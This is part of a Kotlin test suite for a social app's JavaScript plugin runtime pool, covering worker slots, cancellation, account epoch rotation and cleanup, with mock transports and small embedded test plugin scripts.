                    }
                    assertEquals(1, isolatedPool.issues.value[PLUGIN_ID]?.fatalFailures)

                    // Primary runtime (workerLane = null) is completely unaffected & keeps its state and runs concurrently!
                    val primaryCount =
                        isolatedPool
                            .invokeJson(
                                plugin = plugin,
                                key = keyEpoch1,
                                context = context1,
                                method = PAGE_METHOD,
                                request = request("instant"),
                            ).jsonObject["count"]!!
                            .jsonPrimitive.int
                    assertEquals(2, primaryCount)

                    // Slot 1 was evicted, slot 0 is still busy; next worker call recreates slot 1 fresh (count == 1)
                    val recreatedSlot1 =
                        isolatedPool
                            .invokeJsonOnWorkerLane(
                                plugin = plugin,
                                key = keyEpoch1,
                                context = context1,
                                method = PAGE_METHOD,
                                request = request("instant"),
                                lane = "manga.pageImage",
                                maxWorkers = 3,
                            ).jsonObject["count"]!!
                            .jsonPrimitive.int
                    assertEquals(1, recreatedSlot1)

                    // closeIdle() closes idle slot 1 + primary while keeping active slot 0 alive
                    isolatedPool.closeIdle()
                    val remainingKeys = isolatedPool.holderKeys()
                    assertEquals(1, remainingKeys.size)
                    assertEquals("manga.pageImage", remainingKeys.single().workerLane)
                    assertEquals(0, remainingKeys.single().workerSlot)

                    slot0Gate.release.complete(Unit)
                    slot0Busy.await()
                } finally {
                    isolatedPool.close()
                }

                // Account epoch rotation synchronously reclaims old epoch's primary + worker slots
                assertEquals(4, pool.holderKeys().count { it.accountEpoch == "epoch-1" })
                val epoch2Count =
                    pool
                        .invokeJsonOnWorkerLane(
                            plugin = plugin,
                            key = keyEpoch2,
                            context = context1,
                            method = PAGE_METHOD,
                            request = request("instant"),
                            lane = "manga.pageImage",
                            maxWorkers = 3,
                        ).jsonObject["count"]!!
                        .jsonPrimitive.int
                assertEquals(1, epoch2Count)
                assertFalse(pool.holderKeys().any { it.accountEpoch == "epoch-1" })
                assertEquals(1, pool.holderKeys().size)

                // retire(plugin) reclaims all remaining primary and worker slots
                pool.retire(plugin)
                assertTrue(pool.holderKeys().isEmpty())
            } finally {
                pool.close()
            }
        }

    @Test
    fun workerSlotCancellationReleasesActiveCountAndRetiresOnlyCancelledSlot() =
        runBlocking {
            val plugin = install(pageScript(WORKER_PAGE))
            val transport = GateTransport()
            val pool = PluginRuntimePool(fileSystem, transport)
            val context = accountContext(plugin, "first", "https://one.example", MemoryCredential())
            val key = PluginRuntimeKeyV1.account(PLUGIN_ID, plugin.installed.packageHash, "https://one.example", "first", "epoch-1")
            try {
                // Warm primary runtime
                val primaryFirst =
                    pool
                        .invokeJson(
                            plugin = plugin,
                            key = key,
                            context = context,
                            method = PAGE_METHOD,
                            request = request("instant"),
                        ).jsonObject["count"]!!
                        .jsonPrimitive.int
                assertEquals(1, primaryFirst)
                // Launch and cancel a worker call on slot 0
                val job =
                    launch {
                        pool.invokeJsonOnWorkerLane(
                            plugin = plugin,
                            key = key,
                            context = context,
                            method = PAGE_METHOD,
                            request = request("pendingPromise"),
                            lane = "manga.pageImage",
                            maxWorkers = 3,
                        )
                    }
                delay(100)
                job.cancelAndJoin()
                assertTrue(pool.issues.value.isEmpty())
                // Primary runtime kept its state, while cancelled slot 0 was retired cleanly
                val primarySecond =
                    pool
                        .invokeJson(
                            plugin = plugin,
                            key = key,
                            context = context,
                            method = PAGE_METHOD,
                            request = request("instant"),
                        ).jsonObject["count"]!!
                        .jsonPrimitive.int
                assertEquals(2, primarySecond)
                val keys = pool.holderKeys()
                assertEquals(1, keys.size)
                assertEquals(null, keys.single().workerLane)
            } finally {
                pool.close()
            }
        }

    @Test
    fun queuedCallRetriesOnFreshRuntimeAfterSiblingCancellation() =
        runBlocking {
            val plugin = install(pageScript(STATEFUL_PAGE))
            val transport = GateTransport()
            val pool = PluginRuntimePool(fileSystem, transport)
            val context = accountContext(plugin, "first", "https://one.example", MemoryCredential())
            try {
                withTimeout(5_000) {
                    coroutineScope {
                        val first = launch { invokePage(pool, plugin, context, request("wait")) }
                        transport.started.await()
                        val queued = async { invokePage(pool, plugin, context, request("normal")) }
                        // Give queued call time to acquire the same Holder and wait on its runtime mutex.
                        delay(50)
                        first.cancel()
                        val result = queued.await()
                        assertEquals(1, result["count"]!!.jsonPrimitive.int)
                        first.join()
                    }
                }
                assertTrue(pool.issues.value.isEmpty())
                // Subsequent call reuses the fresh runtime created by the retried caller.
                assertEquals(2, invokePage(pool, plugin, context, request("normal"))["count"]!!.jsonPrimitive.int)
            } finally {
                transport.release.complete(Unit)
                pool.close()
            }
        }

    @Test
    fun queuedWorkerSlotCallsRetryOnFreshSlotsAfterSiblingCancellations() =
        runBlocking {
            val plugin = install(pageScript(WORKER_PAGE))
            val arrived = AtomicInteger()
            val allThreeBusy = CompletableDeferred<Unit>()
            val releaseGate = CompletableDeferred<Unit>()
            val transport =
                object : CapturingTransport() {
                    override suspend fun execute(request: PluginTransportRequestV1): PluginTransportResponseV1 {
                        if (request.url.endsWith("/wait")) {
                            if (arrived.incrementAndGet() == 3) {
                                allThreeBusy.complete(Unit)
                            }
                            releaseGate.await()
                        }
                        return super.execute(request)
                    }
                }
            val pool = PluginRuntimePool(fileSystem, transport)
            val context = accountContext(plugin, "first", "https://one.example", MemoryCredential())
            val key = PluginRuntimeKeyV1.account(PLUGIN_ID, plugin.installed.packageHash, "https://one.example", "first", "epoch-1")
            try {
                val results =
                    withTimeout(5_000) {
                        coroutineScope {
                            val firstBatch =
                                List(3) {
                                    launch {
                                        pool.invokeJsonOnWorkerLane(
                                            plugin = plugin,
                                            key = key,
                                            context = context,
                                            method = PAGE_METHOD,
                                            request = request("wait"),
                                            lane = "manga.pageImage",
                                            maxWorkers = 3,
                                        )
                                    }
                                }
                            allThreeBusy.await()
                            val secondBatch =
                                List(3) {
                                    async {
                                        pool
                                            .invokeJsonOnWorkerLane(
                                                plugin = plugin,
                                                key = key,
                                                context = context,
                                                method = PAGE_METHOD,
                                                request = request("instant"),
                                                lane = "manga.pageImage",
                                                maxWorkers = 3,
                                            ).jsonObject["count"]!!
                                            .jsonPrimitive.int
                                    }
                                }
                            delay(50)
                            firstBatch.forEach { it.cancel() }
                            secondBatch.awaitAll().also {
                                firstBatch.forEach { job -> job.join() }
                            }
                        }
                    }
                assertEquals(listOf(1, 1, 1), results)
                assertTrue(pool.issues.value.isEmpty())
            } finally {
                releaseGate.complete(Unit)
                pool.close()
            }
        }

    @Test
    fun queuedCallCancelledAlongsideSiblingPropagatesCancellationWithoutRuntimeFailure() =
        runBlocking {
            val plugin = install(pageScript(STATEFUL_PAGE))
            val transport = GateTransport()
            val pool = PluginRuntimePool(fileSystem, transport)
            val context = accountContext(plugin, "first", "https://one.example", MemoryCredential())
            try {
                var queuedFailure: Throwable? = null
                withTimeout(5_000) {
                    coroutineScope {
                        val first = launch { invokePage(pool, plugin, context, request("wait")) }
                        transport.started.await()
                        val queued =
                            launch {
                                try {
                                    invokePage(pool, plugin, context, request("normal"))
                                } catch (error: Throwable) {
                                    queuedFailure = error
                                    throw error
                                }
                            }
                        delay(50)
                        first.cancel()
                        queued.cancel()
                        first.join()
                        queued.join()
                    }
                }
                assertTrue(
                    queuedFailure is CancellationException && queuedFailure !is TimeoutCancellationException,
                    "Expected queued call cancellation without runtime unavailability, got $queuedFailure",
                )
                assertTrue(pool.issues.value.isEmpty())
                assertEquals(1, invokePage(pool, plugin, context, request("normal"))["count"]!!.jsonPrimitive.int)
            } finally {
                transport.release.complete(Unit)
                pool.close()
            }
        }

    private suspend fun install(
        script: String,
        manifest: String = TestFppFactory.validManifest,
    ): RunningPluginV1 {
        TestFppFactory.write(
            input,
            TestFppFactory.validEntries(script = script, manifest = manifest) +
                listOf(
                    "locales/en.json" to "{\"error.missing\":\"Content was not found\"}".encodeToByteArray(),
                    "locales/zh-Hans.json" to
                        "{\"error.missing\":\"找不到内容\",\"error.detail\":\"缺少 {item}，数量 {count}，启用 {active}\"}"
                            .encodeToByteArray(),
                ),
        )
        val namespace = root / "social-plugins-v2"
        val store = PluginStateStore.open(fileSystem, namespace)
        val installer = PluginInstaller(fileSystem, store)
        installer.inspect(input).also { installer.commit(it, confirmed = true, activate = store::install) }
        return PluginStateStore
            .open(fileSystem, namespace)
            .running.plugins
            .getValue(PLUGIN_ID)
    }

    private fun accountContext(
        plugin: RunningPluginV1,
        accountId: String,
        origin: String,
        credential: PluginCredentialAccess,
        locale: String = "en",
    ): PluginInvocationContextV1 =
        PluginInvocationContextV1.account(
            pluginId = PLUGIN_ID,
            platformId = PLATFORM_ID,
            packageHash = plugin.installed.packageHash,
            origin = origin,
            accountId = accountId,
            locale = locale,
            credential = credential,
            httpOrigins = plugin.installed.manifest.permissions.httpOrigins,
        )

    private suspend fun invokePage(
        pool: PluginRuntimePool,
        plugin: RunningPluginV1,
        context: PluginInvocationContextV1,
        request: JsonElement,
        validate: (JsonElement) -> Unit = {},
    ): JsonObject =
        pool
            .invokeJson(
                plugin = plugin,
                key =
                    PluginRuntimeKeyV1.account(
                        PLUGIN_ID,
                        plugin.installed.packageHash,
                        context.metadata.origin,
                        requireNotNull(context.metadata.accountId),
                    ),
                context = context,
                method = PAGE_METHOD,
                request = request,
                validate = validate,
            ).jsonObject
}

private class MemoryCredential(
    private var value: JsonElement = JsonObject(emptyMap()),
) : PluginCredentialAccess {
    private val mutex = Mutex()
    private var revision = 0

    override suspend fun read(): JsonElement = mutex.withLock { value }

    override suspend fun replace(value: JsonElement) {
        mutex.withLock {
            this.value = value
            revision++
        }
    }

    override suspend fun readVersioned(): PluginCredentialSnapshot = mutex.withLock { PluginCredentialSnapshot(value, revision.toString()) }

    override suspend fun replaceIfCurrent(
        value: JsonElement,
        revision: String,
    ): Boolean =
        mutex.withLock {
            if (revision != this.revision.toString()) {
                false
            } else {
                this.value = value
                this.revision++
                true
            }
        }
}

private open class CapturingTransport : PluginHttpTransport {
    val urls: MutableList<String> = java.util.Collections.synchronizedList(mutableListOf())

    override suspend fun execute(request: PluginTransportRequestV1): PluginTransportResponseV1 {
        urls += request.url
        return PluginTransportResponseV1(200, emptyMap(), "ok".encodeToByteArray())
    }
}

private class ConcurrentTransport : CapturingTransport() {
    private val concurrent = AtomicInteger()
    val maxConcurrent = AtomicInteger()

    override suspend fun execute(request: PluginTransportRequestV1): PluginTransportResponseV1 {
        val current = concurrent.incrementAndGet()
        maxConcurrent.updateAndGet { maxOf(it, current) }
        try {
            delay(100)
            return super.execute(request)
        } finally {
            concurrent.decrementAndGet()
        }
    }

    fun reset() {
        concurrent.set(0)
        maxConcurrent.set(0)
    }
}

private class GateTransport : CapturingTransport() {
    val started = CompletableDeferred<Unit>()
    val release = CompletableDeferred<Unit>()

    override suspend fun execute(request: PluginTransportRequestV1): PluginTransportResponseV1 {
        started.complete(Unit)
        release.await()
        return super.execute(request)
    }
}

private class BarrierTransport(
    private val requiredConcurrent: Int,
) : CapturingTransport() {
    private val concurrent = AtomicInteger()
    private val barrierArrivals = AtomicInteger()
    val maxConcurrent = AtomicInteger()
    private val barrierOpen = CompletableDeferred<Unit>()

    override suspend fun execute(request: PluginTransportRequestV1): PluginTransportResponseV1 {
        val current = concurrent.incrementAndGet()
        maxConcurrent.updateAndGet { maxOf(it, current) }
        return try {
            if (request.url.endsWith("/barrier")) {
                if (barrierArrivals.incrementAndGet() >= requiredConcurrent) {
                    barrierOpen.complete(Unit)
                }
                barrierOpen.await()
            }
            super.execute(request)
        } finally {
            concurrent.decrementAndGet()
        }
    }
}

private fun pageScript(pageMethod: String): String =
    """
    defineFlareSocialPlugin({
      detector: { async detect(request, context) { return { match: "none", canonicalOrigin: context.origin }; } },
      login: {
        oauth: {
          async begin() { return { type: "pending" }; },
          async resume() { return { type: "pending" }; },
        },
      },
      capabilities: {
        timeline: { page: $pageMethod },
      },
    });
    """.trimIndent()

private fun request(mode: String): JsonObject = buildJsonObject { put("mode", mode) }

private const val CONTEXT_PAGE =
    """async function(request, context) {
      const credential = await flare.credential.read();
      await flare.http.request({ url: context.origin + "/api" });
      return { accountId: context.accountId, origin: context.origin, credential, locale: await flare.locale.current() };
    }"""

private const val HTTP_PAGE =
    """async function(request, context) {
      const response = await flare.http.request({ url: context.origin + "/wait" });
      return { body: response.body };
    }"""

private const val STATEFUL_PAGE =
    """async function(request) {
      globalThis.__testCount = (globalThis.__testCount || 0) + 1;
      if (request.mode === "pluginError") {
        throw flare.error({ code: "NotFound", message: { key: "error.missing", fallback: "missing" } });
      }
      if (request.mode === "pluginErrorArgs") {
        throw flare.error({
          code: "Validation",
          message: {
            key: "error.detail",
            fallback: "Missing {item}, count {count}, active {active}",
            args: { item: "photo", count: 2, active: true },
          },
        });
      }
      if (request.mode === "throw") throw new Error("synthetic");
      if (request.mode === "waitThrow") {
        await flare.http.request({ url: "https://one.example/wait" });
        throw new Error("synthetic");
      }
      if (request.mode === "wait") {
        await flare.http.request({ url: "https://one.example/wait" });
        return { count: globalThis.__testCount };
      }
      if (request.mode === "pendingPromise") await new Promise(() => {});
      if (request.mode === "eval") return (0, eval)("({ remote: true })");
      if (request.mode === "function") return (() => {}).constructor("return { remote: true }")();
      if (request.mode === "host") {
        await flare.credential.replace({ token: "new 中文 👩‍💻" });
        return {
          credential: await flare.credential.read(),
          random: await flare.crypto.randomHex(16),
          uuid: await flare.crypto.uuid(),
          hash: await flare.crypto.sha256("abc"),
        };
      }
      return { count: globalThis.__testCount };
    }"""

private const val WORKER_PAGE =
    """async function(request) {
      globalThis.__workerCount = (globalThis.__workerCount || 0) + 1;
      if (request.mode === "barrier") {
        await flare.http.request({ url: "https://one.example/barrier" });
        return { count: globalThis.__workerCount };
      }
      if (request.mode === "wait") {
        await flare.http.request({ url: "https://one.example/wait" });
        return { count: globalThis.__workerCount };
      }
      if (request.mode === "throw") throw new Error("synthetic worker failure");
      if (request.mode === "pendingPromise") await new Promise(() => {});
      return { count: globalThis.__workerCount };
    }"""

private const val PAGE_METHOD = "capabilities.timeline.page"
private const val PLUGIN_ID = "dev.dimension.flare.test.plugin"
private const val PLATFORM_ID = "TestPlugin"
